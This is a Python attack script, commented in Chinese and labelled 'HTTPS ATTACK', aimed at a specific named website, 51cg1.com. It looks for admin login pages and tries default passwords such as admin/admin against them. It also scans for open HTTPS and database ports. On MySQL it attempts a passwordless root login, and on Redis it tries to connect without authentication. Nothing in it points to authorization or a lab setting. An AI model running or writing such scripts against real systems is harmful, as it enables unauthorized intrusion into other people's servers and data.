# -*- coding: utf-8 -*-
"""
HTTPS攻击 - 发现后台重定向到HTTPS
"""

import requests
import urllib3
urllib3.disable_warnings()

target = "https://51cg1.com"
s = requests.Session()
s.verify = False

print("="*80)
print("HTTPS ATTACK - 51cg1.com")
print("="*80)

# 1. 测试HTTPS后台
print("\n[1] Testing HTTPS Admin Panels")
print("-"*80)

admin_paths = [
    '/admin',
    '/admin/',
    '/admin/index.php',
    '/admin/login.php',
]

for path in admin_paths:
    url = target + path
    print(f"\n[*] Testing: {url}")
    try:
        r = s.get(url, timeout=10, allow_redirects=True)
        print(f"    Status: {r.status_code}")
        print(f"    Size: {len(r.text)} bytes")
        print(f"    Final URL: {r.url}")
        
        # 检查是否是登录页面
        if r.status_code == 200:
            has_login = 'login' in r.text.lower()
            has_password = 'password' in r.text.lower()
            has_form = '<form' in r.text
            
            print(f"    Has 'login': {has_login}")
            print(f"    Has 'password': {has_password}")
            print(f"    Has form: {has_form}")
            
            if has_login and has_password and has_form:
                print(f"    [!!!] THIS IS A LOGIN PAGE!")
                
                # 提取表单信息
                import re
                forms = re.findall(r'<form[^>]*>(.*?)</form>', r.text, re.DOTALL | re.I)
                if forms:
                    print(f"    Found {len(forms)} form(s)")
                    
                    # 提取输入字段
                    inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\'][^>]*>', forms[0], re.I)
                    print(f"    Input fields: {inputs}")
                
                # 尝试弱密码
                print(f"\n    [*] Trying weak passwords...")
                weak_creds = [
                    ('admin', 'admin'),
                    ('admin', '123456'),
                    ('admin', 'admin123'),
                ]
                
                for username, password in weak_creds:
                    print(f"        Testing: {username}/{password}")
                    # 这里需要根据实际表单结构调整
                    data = {
                        'username': username,
                        'password': password,
                    }
                    try:
                        r2 = s.post(url, data=data, timeout=5)
                        if 'success' in r2.text.lower() or 'dashboard' in r2.text.lower():
                            print(f"        [!!!] LOGIN SUCCESS!")
                        elif 'error' in r2.text.lower() or 'incorrect' in r2.text.lower():
                            print(f"        [-] Login failed")
                    except:
                        pass
    
    except Exception as e:
        print(f"    [-] Error: {e}")

# 2. 测试其他HTTPS端口
print("\n[2] Testing Other HTTPS Ports")
print("-"*80)

ports = [443, 8443]
for port in ports:
    if port == 443:
        url = f"https://51cg1.com/admin"
    else:
        url = f"https://51cg1.com:{port}/admin"
    
    print(f"\n[*] Testing: {url}")
    try:
        r = s.get(url, timeout=5)
        print(f"    Status: {r.status_code}")
        print(f"    Size: {len(r.text)} bytes")
    except Exception as e:
        print(f"    [-] Error: {e}")

# 3. 测试数据库端口
print("\n[3] Testing Database Ports")
print("-"*80)

import socket

db_ports = [
    (3306, "MySQL"),
    (5432, "PostgreSQL"),
    (6379, "Redis"),
    (27017, "MongoDB"),
]

for port, name in db_ports:
    print(f"\n[*] Testing {name} on port {port}")
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(2)
    result = sock.connect_ex(('51cg1.com', port))
    if result == 0:
        print(f"    [+] Port {port} is OPEN")
        print(f"    [!] {name} is accessible!")
        
        # 尝试连接
        if name == "MySQL":
            try:
                import pymysql
                conn = pymysql.connect(
                    host='51cg1.com',
                    port=port,
                    user='root',
                    password='',
                    connect_timeout=3
                )
                print(f"    [!!!] MySQL LOGIN SUCCESS (no password)!")
                conn.close()
            except:
                print(f"    [-] Cannot login to MySQL")
        
        elif name == "Redis":
            try:
                import redis
                r = redis.Redis(host='51cg1.com', port=port, socket_timeout=3)
                r.ping()
                print(f"    [!!!] Redis is accessible (no auth)!")
            except:
                print(f"    [-] Cannot access Redis")
    
    sock.close()

print("\n" + "="*80)
print("DONE")
print("="*80)
